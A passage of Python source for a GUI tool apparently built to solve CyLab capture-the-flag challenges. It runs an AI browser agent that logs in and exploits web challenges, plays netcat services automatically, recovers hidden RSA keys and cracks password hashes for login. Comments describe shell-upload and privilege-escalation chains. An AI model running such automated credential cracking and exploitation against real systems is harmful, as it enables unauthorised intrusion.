        return "\n\n".join(sections)

    binary_report = run_binary_forensics(path)
    if binary_report:
        sections.append(binary_report)

    hexdump = hex_dump_preview(path)
    if hexdump:
        sections.append(f"Hex dump (first 128 bytes):\n{hexdump}")

    if shutil.which("exiftool"):
        try:
            out = subprocess.run(["exiftool", path], capture_output=True, text=True, timeout=15)
            if out.stdout.strip():
                sections.append("exiftool output:\n" + out.stdout[:3000])
        except Exception:
            pass

    if shutil.which("strings"):
        try:
            out = subprocess.run(["strings", "-n", "6", path], capture_output=True, text=True, timeout=15)
            if out.stdout.strip():
                sections.append("strings output (first 3000 chars):\n" + out.stdout[:3000])
        except Exception:
            pass

    if shutil.which("binwalk"):
        try:
            out = subprocess.run(["binwalk", path], capture_output=True, text=True, timeout=20)
            if out.stdout.strip():
                sections.append("binwalk output:\n" + out.stdout[:3000])
        except Exception:
            pass

    if not sections:
        return None
    return "\n\n".join(sections)


def _extract_pem_candidates(text_blob):
    """Find PEM-formatted keys in a blob of text, either directly present
    or hex-encoded (e.g. a private key hidden as a hex string in an image
    comment/metadata field, which is a common CyLab crypto pattern)."""
    candidates = []

    for m in re.finditer(r"-----BEGIN [^-]+-----.*?-----END [^-]+-----", text_blob, re.DOTALL):
        candidates.append(m.group(0))

    for m in re.finditer(r"(?:[0-9a-fA-F]{2}){40,}", text_blob):
        hexstr = m.group(0)
        if len(hexstr) % 2 != 0:
            hexstr = hexstr[:-1]
        try:
            decoded = bytes.fromhex(hexstr).decode("utf-8", errors="ignore")
        except Exception:
            continue
        if "-----BEGIN" in decoded and "-----END" in decoded:
            m2 = re.search(r"-----BEGIN [^-]+-----.*?-----END [^-]+-----", decoded, re.DOTALL)
            if m2:
                candidates.append(m2.group(0))

    seen, unique = set(), []
    for c in candidates:
        if c not in seen:
            seen.add(c)
            unique.append(c)
    return unique


def _looks_like_plausible_plaintext(data):
    """RSA decrypt() can return without raising even with the WRONG padding
    scheme — the raw decrypted bytes occasionally happen to satisfy PKCS1v15's
    structural check by pure chance, producing garbage that looks 'successful'.
    Only trust a result that actually decodes as mostly-printable text.
    """
    try:
        text = data.decode("utf-8")
    except UnicodeDecodeError:
        return False
    if not text:
        return False
    printable = sum(1 for c in text if c.isprintable() or c in "\n\r\t")
    return printable / len(text) > 0.9


def _attempt_rsa_decrypt(private_key, ciphertext_bytes):
    """Try RSA padding schemes (OAEP first, since it's the modern default;
    PKCS1v15 last, since it can produce false-positive 'successes' on
    mismatched ciphertext). Returns (scheme_name, plaintext) for the first
    result that actually looks like real text, or a low-confidence fallback
    if nothing validated, or (None, None) if every scheme raised.
    """
    schemes = [
        ("OAEP-SHA256", rsa_padding.OAEP(mgf=rsa_padding.MGF1(algorithm=hashes.SHA256()),
                                          algorithm=hashes.SHA256(), label=None)),
        ("OAEP-SHA1", rsa_padding.OAEP(mgf=rsa_padding.MGF1(algorithm=hashes.SHA1()),
                                        algorithm=hashes.SHA1(), label=None)),
        ("PKCS1v15", rsa_padding.PKCS1v15()),
    ]
    fallback = None
    for name, pad in schemes:
        try:
            pt = private_key.decrypt(ciphertext_bytes, pad)
        except Exception:
            continue
        if _looks_like_plausible_plaintext(pt):
            return name, pt, True
        if fallback is None:
            fallback = (name, pt)
    if fallback:
        return fallback[0], fallback[1], False
    return None, None, False


def crypto_auto_decrypt(paths, forensics_map):
    """Given a set of attached files, look for a hidden/embedded RSA private
    key (plain or hex-encoded) in any of them, then try to RSA-decrypt every
    other attached file with it. Returns (flag_or_None, plaintext_or_None, log_lines).
    """
    log = []
    if not CRYPTOGRAPHY_AVAILABLE:
        return None, None, ["The 'cryptography' package isn't installed. Run: pip install cryptography"]

    combined_text = ""
    raw_bytes_map = {}
    for p in paths:
        try:
            with open(p, "rb") as f:
                raw = f.read()
            raw_bytes_map[p] = raw
            combined_text += "\n" + raw.decode("latin-1", errors="ignore")
        except Exception as e:
            log.append(f"Could not read {p}: {e}")
        fx = forensics_map.get(p)
        if fx:
            combined_text += "\n" + fx

    pem_candidates = _extract_pem_candidates(combined_text)
    log.append(f"Found {len(pem_candidates)} PEM key candidate(s) across attached files.")
    if not pem_candidates:
        log.append("No embedded PEM key found — this may not be an RSA-key-hidden-in-a-file challenge.")
        return None, None, log

    private_key = None
    used_pem = None
    for pem in pem_candidates:
        try:
            private_key = serialization.load_pem_private_key(pem.encode(), password=None)
            used_pem = pem
            log.append("Successfully parsed a PEM private key.")
            break
        except Exception as e:
            log.append(f"A PEM candidate failed to parse ({e}) — trying next if any.")
            continue

    if not private_key:
        return None, None, log

    flag_pattern = FLAG_PATTERN
    low_confidence_result = None

    for p, raw in raw_bytes_map.items():
        if used_pem and used_pem.encode() in raw:
            continue  # this is the file the key came from, skip as ciphertext source

        name, pt, validated = _attempt_rsa_decrypt(private_key, raw)
        if not pt:
            # maybe the ciphertext file is text-encoded (hex) rather than raw binary
            try:
                stripped = re.sub(r"\s", "", raw.decode("ascii"))
                if re.fullmatch(r"[0-9a-fA-F]+", stripped):
                    name, pt, validated = _attempt_rsa_decrypt(private_key, bytes.fromhex(stripped))
            except Exception:
                pass

        if pt and validated:
            log.append(f"Decrypted {os.path.basename(p)} using {name} padding (validated as real text).")
            text = pt.decode("utf-8", errors="replace")
            m = flag_pattern.search(text)
            return (m.group(0) if m else None), text, log
        elif pt and not validated and low_confidence_result is None:
            log.append(
                f"{os.path.basename(p)}: {name} decrypted without error, but the result doesn't "
                "look like real text — likely the wrong padding scheme, not a genuine match."
            )
            low_confidence_result = pt.decode("utf-8", errors="replace")

    if low_confidence_result:
        log.append("No high-confidence decryption found. Low-confidence result available but not trusted.")
    else:
        log.append("Found a private key but couldn't decrypt any other attached file with it.")
    return None, None, log


class CTFApp(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("CyLab CTF AI Assistant")
        self.geometry("880x720")
        self.minsize(700, 580)

        self.cfg = load_config()
        self.api_key = self.cfg.get("api_key") or os.environ.get("ANTHROPIC_API_KEY")
        self.attached_paths = []          # list of file paths, e.g. [flag.jpg, secret.enc]
        self.file_forensics_map = {}      # path -> forensics text
        self.client = None
        self.web_recon_text = None

        self._build_ui()

        if not self.api_key:
            self.after(300, self._prompt_for_key)
        else:
            self._init_client()

        self.after(100, self._fix_macos_blank_window)

    def _fix_macos_blank_window(self):
        # Known Tk/macOS bug: the window sometimes renders fully blank until
        # it's resized or moved. Nudge it programmatically so the person
        # doesn't have to manually drag the window every launch.
        if sys.platform != "darwin":
            return
        try:
            self.update_idletasks()
            x, y = self.winfo_x(), self.winfo_y()
            w, h = self.winfo_width(), self.winfo_height()
            self.geometry(f"{w}x{h}+{x+1}+{y}")
            self.after(50, lambda: self.geometry(f"{w}x{h}+{x}+{y}"))
            self.after(120, lambda: self.wm_attributes("-topmost", True))
            self.after(220, lambda: self.wm_attributes("-topmost", False))
        except Exception:
            pass

    # ---------- UI ----------
    def _build_ui(self):
        top = ttk.Frame(self, padding=10)
        top.pack(fill="x")

        ttk.Label(top, text="Category:").grid(row=0, column=0, sticky="w")
        self.category_var = tk.StringVar(value="Auto-detect")
        ttk.Combobox(
            top, textvariable=self.category_var, width=16, state="readonly",
            values=["Auto-detect", "Crypto", "Web", "Forensics", "Reverse", "Pwn", "OSINT", "Misc"],
        ).grid(row=0, column=1, sticky="w", padx=(4, 20))

        ttk.Label(top, text="Model:").grid(row=0, column=2, sticky="w")
        self.model_var = tk.StringVar(value=list(MODEL_OPTIONS.keys())[1])  # default Haiku = cheap
        ttk.Combobox(
            top, textvariable=self.model_var, width=32, state="readonly",
            values=list(MODEL_OPTIONS.keys()),
        ).grid(row=0, column=3, sticky="w", padx=4)

        ttk.Button(top, text="API Key…", command=self._prompt_for_key).grid(row=0, column=4, padx=(20, 0))

        ttk.Label(self, text="Paste the question below:", padding=(10, 6, 10, 0)).pack(anchor="w")
        self.question_box = scrolledtext.ScrolledText(self, height=8, wrap="word")
        self.question_box.pack(fill="x", padx=10)

        # ---- Single smart link field: paste a web challenge URL OR a file
        # download link — the app figures out which one it is by itself. ----
        link_row = ttk.Frame(self, padding=(10, 8, 10, 0))
        link_row.pack(fill="x")
        ttk.Label(link_row, text="Link (optional — web challenge URL or file download link):").pack(side="left")
        self.link_var = tk.StringVar()
        ttk.Entry(link_row, textvariable=self.link_var, width=34).pack(side="left", padx=8)

        main_btn_row = ttk.Frame(self, padding=(10, 6, 10, 0))
        main_btn_row.pack(fill="x")
        self.solve_btn = ttk.Button(main_btn_row, text="Solve ▶", command=self._on_solve)
        self.solve_btn.pack(side="left")
        self.status_label = ttk.Label(main_btn_row, text="", foreground="#666")
        self.status_label.pack(side="left", padx=12)
        ttk.Button(main_btn_row, text="Open answers.xlsx", command=self._open_excel).pack(side="right")

        # ---- Everything below is optional / power-user stuff, hidden by default ----
        self._advanced_visible = False
        toggle_row = ttk.Frame(self, padding=(10, 8, 10, 0))
        toggle_row.pack(fill="x")
        self.advanced_toggle_btn = ttk.Button(
            toggle_row, text="Show advanced options ▾", command=self._toggle_advanced,
        )
        self.advanced_toggle_btn.pack(side="left")

        self.advanced_frame = ttk.Frame(self)

        ttk.Label(self.advanced_frame,
                  text="Only need these for manual/multi-file challenges, netcat, or picking a specific mode:",
                  foreground="#888").pack(anchor="w", padx=10, pady=(6, 2))

        manual_row = ttk.Frame(self.advanced_frame, padding=(10, 2, 10, 0))
        manual_row.pack(fill="x")
        ttk.Button(manual_row, text="Fetch recon only", command=self._on_fetch_recon).pack(side="left")
        ttk.Button(manual_row, text="Rate-sweep only", command=self._on_auto_solve).pack(side="left", padx=(6, 0))
        ttk.Button(manual_row, text="Agent only (no sweep)", command=self._on_agent_solve).pack(side="left", padx=(6, 0))
        self.recon_status_label = ttk.Label(manual_row, text="", foreground="#666")
        self.recon_status_label.pack(side="left", padx=10)

        # Multi-stage exploit chains (upload shell -> explore -> privesc)
        # often need more turns/time than a simple lookup challenge. Exposed
        # here as a dial instead of a fixed limit buried in code — bump these
        # up for a challenge you know has multiple stages (e.g. the hints
        # mention "check sudo -l" after getting a shell).
        budget_row = ttk.Frame(self.advanced_frame, padding=(10, 6, 10, 0))
        budget_row.pack(fill="x")
        ttk.Label(budget_row, text="Agent budget — max steps:").pack(side="left")
        self.max_steps_var = tk.StringVar(value="60")
        ttk.Entry(budget_row, textvariable=self.max_steps_var, width=6).pack(side="left", padx=(4, 16))
        ttk.Label(budget_row, text="time budget (sec):").pack(side="left")
        self.time_budget_var = tk.StringVar(value="300")
        ttk.Entry(budget_row, textvariable=self.time_budget_var, width=6).pack(side="left", padx=4)
        ttk.Label(budget_row, text="self-retry attempts:").pack(side="left", padx=(16, 0))
        self.retry_attempts_var = tk.StringVar(value="3")
        ttk.Entry(budget_row, textvariable=self.retry_attempts_var, width=4).pack(side="left", padx=4)

        nc_row = ttk.Frame(self.advanced_frame, padding=(10, 6, 10, 0))
        nc_row.pack(fill="x")
        ttk.Label(nc_row, text="Netcat target (host port, e.g. \"example.com 1234\"):").pack(side="left")
        self.nc_target_var = tk.StringVar()
        ttk.Entry(nc_row, textvariable=self.nc_target_var, width=28).pack(side="left", padx=8)
        ttk.Button(nc_row, text="Auto-solve (netcat)", command=self._on_auto_solve_netcat).pack(side="left")
        self.nc_status_label = ttk.Label(nc_row, text="", foreground="#666")
        self.nc_status_label.pack(side="left", padx=10)

        # Prep-work file download — no AI call, so you can pull in several
        # file links (source code, db dumps, etc.) before the final Solve
        # that actually spends API budget on the real analysis/exploitation.
        prep_file_row = ttk.Frame(self.advanced_frame, padding=(10, 6, 10, 0))
        prep_file_row.pack(fill="x")
        ttk.Label(prep_file_row, text="Fetch file link (no AI call — just downloads + attaches):").pack(side="left")
        self.prep_file_url_var = tk.StringVar()
        ttk.Entry(prep_file_row, textvariable=self.prep_file_url_var, width=28).pack(side="left", padx=8)
        ttk.Button(prep_file_row, text="Fetch & Attach", command=self._on_prep_fetch_file).pack(side="left")
        self.prep_file_status = ttk.Label(prep_file_row, text="", foreground="#666")
        self.prep_file_status.pack(side="left", padx=10)

        file_row = ttk.Frame(self.advanced_frame, padding=(10, 6, 10, 0))
        file_row.pack(fill="x")
        self.file_label = ttk.Label(file_row, text="No file attached", foreground="#666")
        self.file_label.pack(side="left")
        ttk.Button(file_row, text="Attach file(s)…", command=self._attach_file).pack(side="left", padx=10)
        ttk.Button(file_row, text="Clear files", command=self._clear_file).pack(side="left")
        ttk.Button(file_row, text="Try auto-decrypt (RSA)", command=self._on_auto_decrypt).pack(side="left", padx=(10, 0))

        self.analysis_label = ttk.Label(self, text="Analysis:", padding=(10, 10, 10, 0))
        self.analysis_label.pack(anchor="w")
        self.output_box = scrolledtext.ScrolledText(self, wrap="word", state="disabled")
        self.output_box.pack(fill="both", expand=True, padx=10, pady=(0, 10))
        self.output_box.tag_configure("answer", font=("TkDefaultFont", 11, "bold"), foreground="#0a7a2f")

    def _toggle_advanced(self):
        self._advanced_visible = not self._advanced_visible
        if self._advanced_visible:
            # Insert it right before the "Analysis:" label, regardless of
            # packing order so far, so it always lands in the same spot.
            self.advanced_frame.pack(fill="x", before=self.analysis_label)
            self.advanced_toggle_btn.config(text="Hide advanced options ▴")
        else:
            self.advanced_frame.pack_forget()
            self.advanced_toggle_btn.config(text="Show advanced options ▾")

    # ---------- API key ----------
    def _prompt_for_key(self):
        # Uses a custom dialog with forced light colors instead of
        # tkinter.simpledialog — on macOS in dark mode, simpledialog's
        # label/entry text can render invisible (dark text on dark bg).
        dialog = tk.Toplevel(self)
        dialog.title("Anthropic API Key")
        dialog.configure(bg="white")
        dialog.resizable(False, False)
        dialog.transient(self)
        dialog.grab_set()

        tk.Label(
            dialog,
            text="Enter your Anthropic API key:\n(saved locally in config.json, only sent to api.anthropic.com)",
            bg="white", fg="black", justify="left", padx=16, pady=12,
        ).pack(anchor="w")

        key_var = tk.StringVar()
        entry = tk.Entry(
            dialog, textvariable=key_var, show="*", width=50,
            bg="white", fg="black", insertbackground="black",
            highlightthickness=1, highlightbackground="#999",
        )
        entry.pack(padx=16, pady=(0, 12), fill="x")
        entry.focus_set()

        result = {"key": None}

        def on_ok():
            result["key"] = key_var.get().strip()
            dialog.destroy()

        def on_cancel():
            dialog.destroy()

        btn_frame = tk.Frame(dialog, bg="white")
        btn_frame.pack(pady=(0, 14))
        tk.Button(btn_frame, text="OK", command=on_ok, width=10).pack(side="left", padx=6)
        tk.Button(btn_frame, text="Cancel", command=on_cancel, width=10).pack(side="left", padx=6)

        entry.bind("<Return>", lambda e: on_ok())
        dialog.update_idletasks()
        # Center the dialog over the main window
        x = self.winfo_x() + (self.winfo_width() // 2) - (dialog.winfo_width() // 2)
        y = self.winfo_y() + (self.winfo_height() // 2) - (dialog.winfo_height() // 2)
        dialog.geometry(f"+{max(x, 0)}+{max(y, 0)}")
        dialog.wait_window()

        key = result["key"]
        if key:
            self.api_key = key
            self.cfg["api_key"] = self.api_key
            save_config(self.cfg)
            self._init_client()

    def _init_client(self):
        try:
            self.client = anthropic.Anthropic(api_key=self.api_key)
        except Exception as e:
            messagebox.showerror("Error", f"Could not initialize Anthropic client:\n{e}")

    # ---------- auto-solve (browser automation) ----------
    def _on_auto_solve(self):
        if not PLAYWRIGHT_AVAILABLE:
            messagebox.showerror(
                "Playwright not installed",
                "This feature needs Playwright. In Terminal, run:\n\n"
                "pip install playwright\nplaywright install chromium\n\n"
                "then restart the app.",
            )
            return
        url = self.link_var.get().strip()
        if not url:
            messagebox.showwarning("No URL", "Enter the challenge URL first.")
            return
        self.recon_status_label.config(text="Opening browser, training…")
        self._set_output("Launching a browser window and clicking through the challenge — watch it work…")
        thread = threading.Thread(target=self._run_auto_solve, args=(url,), daemon=True)
        thread.start()

    def _run_auto_solve(self, url):
        try:
            flag, page_text, log = auto_solve_challenge(url)
        except Exception as e:
            self.after(0, lambda: self.recon_status_label.config(text="Auto-solve error"))
            self.after(0, lambda: messagebox.showerror("Auto-solve failed", str(e)))
            return

        log_text = "\n".join(log[-20:])  # keep it readable
        if flag:
            result_text = f"ANSWER: {flag}\n\nAuto-solve log (last steps):\n{log_text}"
            self.after(0, lambda: self.recon_status_label.config(text="Flag found ✓"))
            append_to_excel("Web (auto-solved)", f"[Auto-solved] {url}", None, flag, result_text)
        else:
            snippet = page_text[:1500] if page_text else "(no page text captured)"
            result_text = (
                "No flag confirmed automatically. Here's what the automation saw — "
                "you may need to interact with it manually if the button labels "
                "weren't recognized:\n\n"
                f"Auto-solve log (last steps):\n{log_text}\n\n"
                f"Last page text seen:\n{snippet}"
            )
            self.after(0, lambda: self.recon_status_label.config(text="Stopped without a confirmed flag"))

        self.after(0, self._set_output, result_text)

    def _build_file_context_for_agent(self):
        """Turn attached files into verified, agent-ready context: database
        dumps, source code, and — importantly — automatically cracked
        passwords for any hashes found, so the web agent works from facts
        rather than guesses."""
        if not self.attached_paths:
            return ""
        parts = []
        cracked = []
        for path in self.attached_paths:
            name = os.path.basename(path)
            db_dump = read_sqlite_db(path)
            if db_dump:
                parts.append(f"[Contents of attached database {name}]\n{db_dump[:4000]}")
                # Auto-crack any 32/40/64-hex-char hashes we can find in the dump
                for h in set(re.findall(r"\b[0-9a-fA-F]{32,64}\b", db_dump)):
                    pw, algo = crack_password_hash(h)
                    if pw:
                        cracked.append(f"  - {algo} hash {h[:20]}... = password {pw!r}")
                continue
            mime, _ = mimetypes.guess_type(path)
            if not (mime and mime.startswith("image/")):
                try:
                    with open(path, "r", errors="strict") as f:
                        parts.append(f"[Source of attached file {name}]\n{f.read(6000)}")
                except Exception:
                    pass
        if cracked:
            parts.append("[VERIFIED cracked credentials — use these EXACT passwords to log in, "
                         "do not guess others]\n" + "\n".join(cracked))
        if not parts:
            return ""
        return ("--- Verified analysis of the files I attached (use this, it is factual) ---\n"
                + "\n\n".join(parts))

    # ---------- AI agent (general-purpose: register/login/explore/exploit) ----------
    def _on_agent_solve(self):
        url = self.link_var.get().strip()
        if not url:
            messagebox.showwarning("No URL", "Enter the challenge URL first.")
            return
        if not PLAYWRIGHT_AVAILABLE:
            messagebox.showerror(
                "Playwright not installed",
                "This feature needs Playwright. In Terminal, run:\n\n"
                "pip install playwright\nplaywright install chromium\n\n"
                "then restart the app.",
            )
            return
        if not self.api_key or not self.client:
            self._prompt_for_key()
            if not self.client:
                return

        question = self.question_box.get("1.0", "end").strip()
        model_id = MODEL_OPTIONS[self.model_var.get()]
        max_steps, time_budget, _retry_attempts = self._get_agent_budget()
        self.recon_status_label.config(text=f"Agent working (up to {max_steps} steps / {time_budget}s) — watch the browser…")
        self._set_output(
            "Launching a browser and letting Claude decide each step live "
            "(register/login/click/inspect cookies/etc.) — watch it work…"
        )
        thread = threading.Thread(target=self._run_agent_solve, args=(url, question, model_id, max_steps, time_budget), daemon=True)
        thread.start()

    def _run_agent_solve(self, url, question, model_id, max_steps=60, time_budget=300):
        try:
            flag, log = agentic_web_solve(url, question, self.client, model_id,
                                           time_budget_seconds=time_budget, max_steps=max_steps)
        except Exception as e:
            self.after(0, lambda: self.recon_status_label.config(text="Agent error"))
            self.after(0, lambda: messagebox.showerror("Agent failed", str(e)))
            return

        log_text = "\n".join(log[-30:])
        if flag:
            result_text = f"ANSWER: {flag}\n\nAgent log (last steps):\n{log_text}"
            self.after(0, lambda: self.recon_status_label.config(text="Flag found ✓"))
            append_to_excel("Web (AI agent)", f"[Agent] {url}", None, flag, result_text)
        else:
            result_text = (
                "The agent stopped without a confirmed flag. Here's what it tried — "
                "the browser window is still open if you want to finish it manually:\n\n"
                f"Agent log (last steps):\n{log_text}"
            )
            self.after(0, lambda: self.recon_status_label.config(text="Stopped without a confirmed flag"))

        self.after(0, self._set_output, result_text)

    # ---------- auto-solve (netcat) ----------
    def _on_auto_solve_netcat(self):
        target = self.nc_target_var.get().strip()
        if not target:
            messagebox.showwarning("No target", 'Enter the netcat target, e.g. "aureolin-pixie.cylabacademy.net 56707".')
            return
        parts = target.replace(":", " ").split()
        if len(parts) != 2:
            messagebox.showwarning("Bad format", 'Use "host port", e.g. "example.com 1234" (space or colon separated).')
            return
        host, port_str = parts
        try:
            port = int(port_str)
        except ValueError:
            messagebox.showwarning("Bad port", f"'{port_str}' isn't a valid port number.")
            return

        if not self.api_key or not self.client:
            self._prompt_for_key()
            if not self.client:
                return

        model_id = MODEL_OPTIONS[self.model_var.get()]
        self.nc_status_label.config(text="Connecting…")
        self._set_output(f"Connecting to {host}:{port} and playing through the scenario — watch the log update…")
        thread = threading.Thread(target=self._run_auto_solve_netcat, args=(host, port, model_id), daemon=True)
        thread.start()

    def _run_auto_solve_netcat(self, host, port, model_id):
        try:
            flag, log = netcat_auto_solve(host, port, self.client, model_id)
        except Exception as e:
            self.after(0, lambda: self.nc_status_label.config(text="Auto-solve error"))
            self.after(0, lambda: messagebox.showerror("Netcat auto-solve failed", str(e)))
            return

        transcript = "\n\n".join(log[-30:])  # keep it readable
        target_str = f"{host}:{port}"
        if flag:
            result_text = f"ANSWER: {flag}\n\nTranscript (last steps):\n{transcript}"
            self.after(0, lambda: self.nc_status_label.config(text="Flag found ✓"))
            append_to_excel("Netcat (auto-solved)", f"[Auto-solved] {target_str}", None, flag, result_text)
        else:
            result_text = (
                "No flag confirmed automatically. Here's the transcript so far — "
                "you can connect manually with:\n"
                f"  nc {host} {port}\n\n"
                f"Transcript (last steps):\n{transcript}"
            )
            self.after(0, lambda: self.nc_status_label.config(text="Stopped without a confirmed flag"))

        self.after(0, self._set_output, result_text)

    # ---------- web recon ----------
    def _on_fetch_recon(self):
        url = self.link_var.get().strip()
        if not url:
            messagebox.showwarning("No URL", "Enter a target URL first.")
            return
        self.recon_status_label.config(text="Fetching…")
        thread = threading.Thread(target=self._run_fetch_recon, args=(url,), daemon=True)
        thread.start()

    def _run_fetch_recon(self, url):
        text, error = fetch_web_recon(url)
        self.web_recon_text = text
        if error:
            self.after(0, lambda: self.recon_status_label.config(text="Fetch failed"))
            self.after(0, lambda: messagebox.showerror("Recon fetch failed", error))
        else:
            size_kb = len(text or "") / 1024
            self.after(0, lambda: self.recon_status_label.config(
                text=f"Recon fetched ({size_kb:.1f} KB) ✓ — page source, headers, cookies, robots.txt included"
            ))

    # ---------- file attach (supports multiple files, e.g. jpg + enc together) ----------
    # ---------- prep-work file fetch (no AI call — just download + forensics) ----------
    def _on_prep_fetch_file(self):
        url = self.prep_file_url_var.get().strip()
        if not url:
            messagebox.showwarning("No URL", "Paste a file download link first.")
            return
        self.prep_file_status.config(text="Downloading…")
        thread = threading.Thread(target=self._run_prep_fetch_file, args=(url,), daemon=True)
        thread.start()

    def _run_prep_fetch_file(self, url):
        path, error = download_file_from_url(url)
        if error:
            self.after(0, lambda: self.prep_file_status.config(text="Download failed"))
            self.after(0, lambda: messagebox.showerror("Download failed", error))
            return

        size_kb = os.path.getsize(path) / 1024
        self.after(0, lambda: self.prep_file_status.config(
            text=f"Downloaded {os.path.basename(path)} ({size_kb:.1f} KB) ✓"
        ))

        def add_and_scan():
            if path not in self.attached_paths:
                self.attached_paths.append(path)
            self._update_file_label(running=True)
            thread = threading.Thread(target=self._run_file_forensics, args=(path,), daemon=True)
            thread.start()

        self.after(0, add_and_scan)

    def _attach_file(self):
        paths = filedialog.askopenfilenames(title="Attach one or more files for context")
        if not paths:
            return
        for p in paths:
            if p not in self.attached_paths:
                self.attached_paths.append(p)
        self._update_file_label(running=True)
        for p in paths:
            thread = threading.Thread(target=self._run_file_forensics, args=(p,), daemon=True)
            thread.start()

    def _run_file_forensics(self, path):
        text = run_file_forensics(path)
        self.file_forensics_map[path] = text
        self.after(0, lambda: self._update_file_label(running=False))

    def _update_file_label(self, running=False):
        if not self.attached_paths:
            self.file_label.config(text="No file attached")
            return
        names = [os.path.basename(p) for p in self.attached_paths]
        done = sum(1 for p in self.attached_paths if p in self.file_forensics_map)
        shown = ", ".join(names) if len(names) <= 3 else f"{', '.join(names[:3])}, +{len(names)-3} more"
        if running or done < len(self.attached_paths):
            self.file_label.config(text=f"Attached ({done}/{len(names)} scanned): {shown}")
        else:
            self.file_label.config(text=f"Attached ({len(names)}) — hex/metadata/strings included ✓: {shown}")

    def _clear_file(self):
        self.attached_paths = []
        self.file_forensics_map = {}
        self.file_label.config(text="No file attached")

    # ---------- auto-decrypt (RSA key hidden in an attached file) ----------
    def _on_auto_decrypt(self):
        if not CRYPTOGRAPHY_AVAILABLE:
            messagebox.showerror(
                "cryptography not installed",
                "This feature needs the 'cryptography' package. In Terminal, run:\n\n"
                "pip install cryptography\n\nthen restart the app.",
            )
            return
        if len(self.attached_paths) < 2:
            messagebox.showwarning(
                "Need 2+ files",
                "Attach at least two files first — one that likely hides the key "
                "(e.g. an image) and one that's the encrypted data (e.g. a .enc file). "
                "You can attach either by browsing or via the File URL box above.",
            )
            return
        self._set_output("Scanning attached files for a hidden RSA key and attempting decryption…")
        thread = threading.Thread(target=self._run_auto_decrypt, daemon=True)
        thread.start()

    def _run_auto_decrypt(self):
        flag, plaintext, log = crypto_auto_decrypt(self.attached_paths, self.file_forensics_map)
        log_text = "\n".join(log)
        filenames = ", ".join(os.path.basename(p) for p in self.attached_paths)

        if plaintext:
            result_text = f"ANSWER: {flag or '(decrypted, but no flag{...} pattern found — see plaintext below)'}\n\n"
            result_text += f"Decrypted plaintext:\n{plaintext}\n\nLog:\n{log_text}"
            append_to_excel("Crypto (auto-decrypted)", f"[Auto-decrypt] {filenames}", None,
                             flag or "(see plaintext)", result_text)
        else:
            result_text = (
                "Couldn't auto-decrypt. Here's what it found — you may need to "
                "handle this one via the normal Analyze button instead:\n\n"
                f"Log:\n{log_text}"
            )

        self.after(0, self._set_output, result_text)

    def _open_excel(self):
        ensure_excel()
        try:
            if sys.platform.startswith("darwin"):
                subprocess.run(["open", str(EXCEL_PATH)])
            elif os.name == "nt":
                os.startfile(str(EXCEL_PATH))  # noqa
            else:
                subprocess.run(["xdg-open", str(EXCEL_PATH)])
        except Exception as e:
            messagebox.showinfo("answers.xlsx", f"File is at:\n{EXCEL_PATH}\n\n(Couldn't auto-open: {e})")

    # ---------- unified Solve: question + an optional smart link ----------
    def _on_solve(self):
        question = self.question_box.get("1.0", "end").strip()
        link = self.link_var.get().strip()
        if not question and not link:
            messagebox.showwarning("Empty", "Paste a question first (a link alone isn't enough context).")
            return
        if not self.api_key or not self.client:
            self._prompt_for_key()
            if not self.client:
                return

        self.solve_btn.config(state="disabled")
        self.status_label.config(text="Working…")
        self._set_output("")

        thread = threading.Thread(target=self._run_solve, args=(question, link), daemon=True)
        thread.start()

    def _run_solve(self, question, link):
        """Routes based on whether a link was given and what kind it is:
        no link -> plain Analyze; a file link -> download + forensics, fold
        into Analyze; a webpage link -> hand off to the autonomous browser
        agent (smart_web_solve), which itself falls back to a rate-sweep or
        general click-through strategy as needed.
        """
        if not link:
            self._run_analysis(question)
            return

        try:
            kind, reason = detect_url_kind(link)
        except Exception as e:
            kind, reason = "webpage", f"detection failed ({e}), defaulting to webpage"
        self.after(0, lambda: self.status_label.config(text=f"Link detected as: {kind} ({reason})"))

        if kind == "file":
            path, error = download_file_from_url(link)
            if error:
                self.after(0, self._show_error, error)
                return
            self.file_forensics_map[path] = run_file_forensics(path)
            if path not in self.attached_paths:
                self.attached_paths.append(path)
            self.after(0, lambda: self._update_file_label(running=False))
            self.after(0, lambda: self.status_label.config(
                text=f"Downloaded {os.path.basename(path)} — analyzing…"
            ))
            # Falls straight into the normal Analyze pipeline below — the
            # downloaded file is now just another attached file, so all the
            # existing crypto/forensics/binary/RE handling applies unchanged.
            self._run_analysis(question)
            return

        # kind == "webpage": this needs an interactive challenge site
        # (login/click/exploit), so hand it to the autonomous browser agent.
        if not PLAYWRIGHT_AVAILABLE:
            self.after(0, lambda: self.status_label.config(
                text="Playwright not installed — falling back to recon + text analysis"
            ))
            text, error = fetch_web_recon(link)
            self.web_recon_text = text
            if error:
                self.after(0, self._show_error, error)
                return
            self._run_analysis(question)
            return

        model_id = MODEL_OPTIONS[self.model_var.get()]
        file_context = self._build_file_context_for_agent()
        full_question = (question + "\n\n" + file_context).strip() if file_context else question
        max_steps, time_budget, retry_attempts = self._get_agent_budget()

        self.after(0, lambda: self._set_output(
            f"Opening the page and figuring out what kind of challenge this is "
            f"(up to {retry_attempts} self-correcting attempts, {max_steps} steps / "
            f"{time_budget}s each) — watch the browser window…"
        ))
        try:
            flag, log, attempts_made = autonomous_solve_with_retries(
                link, full_question, self.client, model_id,
                max_attempts=retry_attempts, time_budget_seconds=time_budget, max_steps=max_steps,
            )
        except Exception as e:
            self.after(0, self._show_error, str(e))
            return

        log_text = "\n".join(log[-60:])
        if flag:
            result_text = f"ANSWER: {flag}\n\n(Found on self-correcting attempt {attempts_made}/{retry_attempts})\n\nLog (last steps):\n{log_text}"
            append_to_excel("Web (Autonomous Solve)", f"[Auto] {link}", None, flag, result_text)
            self.after(0, lambda: self.status_label.config(text=f"Flag found ✓ (attempt {attempts_made}/{retry_attempts})"))
        else:
            result_text = (
                f"Exhausted all {retry_attempts} self-correcting attempts without a confirmed flag. "
                "It diagnosed and pivoted strategy automatically between attempts — see the log below "
                "for what each attempt tried and why it thought it failed. The browser window is still "
                "open if you want to take over manually:\n\n"
                f"Log:\n{log_text}"
            )
            self.after(0, lambda: self.status_label.config(text="Exhausted self-retries without a confirmed flag"))

        self.after(0, self._set_output, result_text)
        self.after(0, lambda: self.solve_btn.config(state="normal"))

    def _get_agent_budget(self):
        """Read the max-steps / time-budget / self-retry dials from Advanced
        options, with safe fallbacks and sane clamps so a blank or garbage
        entry can't crash the run or spin forever."""
        try:
            max_steps = int(self.max_steps_var.get().strip())
        except (ValueError, AttributeError):
            max_steps = 60
        try:
            time_budget = int(self.time_budget_var.get().strip())
        except (ValueError, AttributeError):
            time_budget = 300
        try:
